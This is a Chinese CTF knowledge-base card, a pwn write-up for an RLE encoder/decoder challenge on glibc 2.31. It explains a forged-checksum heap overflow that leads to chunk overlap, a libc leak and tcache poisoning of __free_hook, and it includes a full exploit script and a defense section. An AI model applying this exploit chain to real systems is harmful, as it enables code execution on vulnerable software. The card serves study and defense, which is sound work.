---
id: ctf-pwn-rle-decode-forged-length-sum-chunk-size-overlap-freehook
title: RLE 解压器信任文件头长度与 ASCII 和校验：伪造 sum 令 decode 越界写覆盖下一 chunk size，encode 当 free 用后 unsorted 泄地址、tcache 投毒 __free_hook
type: scenario
domain: ctf
path: ctf/pwn
technique: rle-decode-forged-checksum-heap-overflow-chunk-overlap-freehook
tags:
- pwn
- heap
- ctf
- rle
- decode
- checksum
- heap-overflow
- tcache
- unsorted-bin
- free-hook
- glibc-2.31
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1039
  verified_at: '2026-12-10T10:28:37+08:00'
  notes: 已对照原文全文与关键图片核对：decode sum=*(v3+v3[1]+8)、malloc(v3[1]<<6)、decode_0 while(sum) 无写出边界、RLE run 编码与 encode 释放原块等与逆向截图一致；伪造 RLE（0x14/0x760）覆盖下一 chunk size 为 0x1241、unsorted 泄 libc/heap 偏移 0x1ecbe0/0x2130、tcache 0x40 投毒 __free_hook 与原文 PoC/调试截图一致；未实际复现训练环境
url: /docs/ctf/pwn/ctf-pwn-rle-decode-forged-length-sum-chunk-size-overlap-freehook/
draft: false
kb_aliases:
- encoder
- RLE 解压堆溢出
- decode 伪造 sum
- RLE\n magic
- encode 当 delete 用
- chunk size 0x1241
- tcache 投毒 __free_hook
---

## 一句话结论

一个带 upload/download/encode(RLE 压缩)/decode 的菜单文件管理器（glibc 2.31）中，`decode` 从文件头读取「压缩长度」并用 `malloc(长度<<6)` 分配输出缓冲、把数据末尾 4 字节「ASCII 和校验 sum」当作解压写入预算，且解压循环以 `sum != 0` 为终止条件、从不校验写入量是否超过分配大小；攻击者构造伪造的 `RLE\n` 文件（大 sum + 让 sum 自身字节也被当作压缩流解析）即可在 decode 时越界写，把相邻 chunk 的 size 改成覆盖三个块的大值（0x1241），配合 `encode` 释放原缓冲区（当作一次不清索引的 free）复用同一 unsorted chunk 造成重叠；随后用重叠读泄 libc/heap、伪造 0x41 小 chunk 释放进 tcache、投毒 fd 到 `__free_hook` 写 `system`，free `/bin/sh` 拿 shell。

## 原理

- **RLE 块格式**：`encode` 把数据压缩成 `"RLE\n"` + 4 字节压缩长度 + 压缩数据 + 4 字节 sum（压缩数据的 ASCII 字节和）；总块大小 = 压缩长度 + 12，写回该索引的 size 表。压缩流两种 run：首字节高位为 0 时是重复 run（低 7 位为次数，下一字节为重复值），高位为 1 时是字面量 run。
- **encode 是一个「不清索引的 free」**：`encode(index)` 压缩成功后，若原数据在该索引的堆缓冲区里（size>0x10），会 `free(original_ptr)` 并把指针表换成新的压缩块（若压缩块 ≤0x10 则内联到全局 buf）。于是可以在保留该索引（仍可 download/decode/再次操作）的同时，把一个指定大小（本例 0x500）的堆块送入 unsorted bin——这正是后续重叠布局所需的「免费」操作。
- **decode 的信任链**：`decode(index)` 检查 magic 后，直接取文件内的 `v3[1]`（压缩长度）作为 `malloc(v3[1] << 6)` 的分配依据，并从 `v3 + v3[1] + 8` 取 sum，调用 `decode_0(v3 + 2, sum, ptr)`；解压循环 `while (sum)`，每个 run 只做 `sum -= 次数 + 字节值`（字面量为各字节和）并写出解出的字节，全程没有「已写长度 vs malloc 大小」的检查。
- **为什么能越界**：sum 是明文放在攻击者可控文件里的；把它伪造成比真实解压输出更大的值，循环就不会在缓冲区边界停下，而会继续把后续字节（包括 sum 字段自身的 4 个字节）当作压缩流解析并输出，实现无长度上限的堆写。本例把 `0x760` 放在 sum 位置，其小端字节 `60 07 00 00` 会被解析成「0x60 个 0x07」等 run，继续消耗预算。
- **分配大小与释放块对齐**：伪造压缩长度为 `0x14`，则 `malloc(0x14 << 6) = malloc(0x500)`，恰好会复用刚才 `encode(1)` 释放的 0x500 原缓冲区（已进 unsorted bin）；溢出起点紧贴下一个 chunk 头，写入伪造大小 `0x1241 = 0x511 + 0x620 + 0x710`，一次性把后面多个块纳入「同一大块」视图，形成重叠。
- **终止条件必须精确收敛**：`while (sum)` 对正负都不停，只有正好为 0 才退出；伪造 payload 末尾用精心计算的 run（如 `\x06\x70` 等）把剩余 sum 归零，否则会死循环或继续写崩——这是该手法调试成本最高的部分。
- **后续利用**：重叠后 `download` 被改大的索引即可读到 unsorted bin 的 `fd/bk`（泄 libc、heap）；再把重叠区内伪造 `0x41` 的小 chunk 头，让释放按伪造 size 进入 tcache 0x40；借助另一个大块申请改写该 tcache 项的 `fd` 为 `__free_hook`、`key` 清零，两次 `malloc` 分别拿到 `/bin/sh` 块与 `__free_hook`，写入 `system` 后 `free(/bin/sh)` 触发。

## 触发条件

- 程序提供 encode/decode（或解压/解码）+ 可反复 upload/free 的菜单，且 decode 从用户可控数据内部读取「解压后长度/压缩长度」和校验和，解压写入没有边界校验。
- encode/decode 会释放并替换索引对应的堆缓冲区，但索引在操作后仍可继续使用（可制造悬垂/重叠视图）。
- glibc 版本存在 `__free_hook`（本例 2.31；2.34+ 需改打 exit_funcs/IO 链）。
- 能控制上传内容、可多次操作同一/不同索引排布堆。

## 利用步骤

1. 逆向确认 RLE 块格式（magic、长度字段、sum 位置与 run 编码）及 decode 的 `malloc(长度<<6)`、`while(sum)` 逻辑。
2. 构造伪造 RLE：`"RLE\n" + p32(0x14) + 重复 run 序列 + 伪造大 sum`，使 `malloc(0x500)` 复用后续 `encode` 释放的 0x500 块，并让 sum 在恰好把下一 chunk size 改成 0x1241 后归零。
3. `upload(0, len(rle), rle)` 放入伪造文件；`upload(1/2, 0x500, ...)` 布置目标块；`encode(1)` 把块 1 原缓冲释放进 unsorted；`decode(0)` 触发越界，覆盖相邻 chunk size 为 0x1241。
4. 布置多个 0x700/0xe00/0x500 块，`release` 制造 unsorted bin，再 `upload` 复用，使被改大的块覆盖 unsorted 块；`download(1)` 读出 fd 计算 libc 与 heap 基址（本例偏移 0x1ecbe0/0x2130）。
5. 在重叠区伪造 `p64(0)+p64(0x41)` 的 chunk 头，`release` 后进入 tcache 0x40；用大块申请改写该 tcache 项的 `fd=__free_hook`、`key=0`。
6. `malloc` 两次：一块写 `/bin/sh`，一块落在 `__free_hook` 写 `system`；`release(/bin/sh 块)` 得到 shell。

## PoC

原文完整 exp 的关键骨架（pwnplus；地址/偏移为该题固定值，换题需重算）：

```python
from pwnplus import *
context.arch='amd64'; context.log_level='DEBUG'
p=mypwn('./encoder'); libc=ELF('./libc-2.31.so')

def upload(index,size,content):
    readatoi(b'>>\n',1); readatoi(b'FileIdx: ',index)
    readatoi(b'FileSize: ',size); p.sda(b'FileData: ',content)
def download(index): readatoi(b'>>\n',2); readatoi(b'FileIdx: ',index)
def encode(index):   readatoi(b'>>\n',3); readatoi(b'FileIdx: ',index)
def decode(index):   readatoi(b'>>\n',4); readatoi(b'FileIdx: ',index)
def release(index):  readatoi(b'>>\n',5); readatoi(b'FileIdx: ',index)

# 伪造 RLE：压缩长度 0x14 -> malloc(0x500)；sum=0x760 控制越界写入并在末尾精确归零
rle = (b'RLE\n' + p32(0x14) + b'\x68\x20\x60\x20' + b'\x60\x20\x60\x20'*4
       + p32(0x760) + b'\x70\x20\x70\x20' + b'\x01\x41\x01\x12\x06\x00' + b'\x06\x70')

upload(0,len(rle),rle)
upload(1,0x500,b'aaaabbbb'*(32*5))
upload(2,0x500,b'ccccdddd'*32*5)
encode(1)        # 释放 index1 的原始 0x500 缓冲（相当于 free）
decode(0)        # malloc(0x500) 复用该块并越界写，把下一 chunk size 改成 0x1241

# 布置 unsorted bin，重叠读泄 libc/heap
upload(3,0x700,b'eeeeffff'*(32*7)); upload(5,0x700,b'iiiijjjj'*(32*7))
upload(6,0xe00,b'kkkkllll'*(32*0xe)); upload(7,0x700,b'mmmmnnnn'*(32*7))
release(2); upload(4,0x500,b'gggghhhh'*32*5); release(6); download(1)
p.rcvu(b'FileData: '); libcbase=p.uu64()-0x1ecbe0; p.rcv(2); heapbase=p.uu64()-0x2130

# 伪造 0x41 小 chunk 进 tcache，投毒 __free_hook
release(4); release(7)
upload(8,0x520,b'gggghhhh'*32*5+p64(0)+p64(0x41)+p64(0)*4)
release(8); release(1)
upload(9,0x520,b'gggghhhh'*32*5+p64(0)+p64(0x41)+p64(libcbase+libc.symbols['__free_hook'])+p64(0)*3)
upload(10,0x30,b'/bin/sh\0'*6)
upload(11,0x30,p64(libcbase+libc.symbols['system'])*6)
release(10); p.ia()
```

## 变体与关联

- 同类「解码/解析写入量不受分配约束」的 CTF 堆链：base64 按 `len/4*3` 分配但补全多写 1~3 字节改 chunk size，见 [[ctf-pwn-base64-decode-len-rounding-chunk-overlap-freehook]]；序列化解析重复字段膨胀越界，见 [[ctf-pwn-interpreter-serialization-expansion-heap-overflow]]。本卡的根因是「文件内嵌压缩长度 + ASCII 和校验作为写入预算」，与前两者不同。
- 后续打法的通用版本：unsorted bin 泄 libc + tcache 投毒 `__free_hook` 的多张 CTF heap 卡（如 [[ctf-pwn-format-canary-uaf-unsorted-ret2libc-all-protections]] 等）分别覆盖细节；glibc 2.34+ `__free_hook` 不再被调用，需换 `__exit_funcs`/IO 链。
- 关联：原文另提到把 magic 字符串与 `malloc_usable_size` patch 的 checker 可被多种方式欺骗（如 patch 成 malloc 也过），说明该 check 只做行为校验、不构成漏洞修复。

## 检测与防御

- 修复：decode 分配后必须按实际解压输出长度做边界检查（写出前判断 remaining ≥ run 长度）；压缩长度与校验和应来自可信来源或以实际数据重新计算，不能直接采信文件内字段；解压循环用「剩余输出容量」而非「校验和」作终止条件。
- 加固：glibc 2.34+ 移除 `__free_hook` 调用、开启 tcache key/安全链接检查；菜单索引在释放后置空（消除悬垂/重叠视图）；对 encode/decode 后的大小表与指针表一致性做校验。
- 检测（分析侧）：解压函数同时出现「malloc(头字段<<k)」「while(校验和)」「memcpy/memset 写出」是典型签名；堆上出现被改大的 chunk size 后紧跟 unsorted fd 泄漏、tcache fd 指向 libc 地址（`__free_hook` 等）属攻击现场。
- 检测（运行时）：进程在解压时写入范围跨越 chunk 边界、随后 free 触发 libc 符号调用；监控 `__free_hook` 等 glibc 钩子被改写。
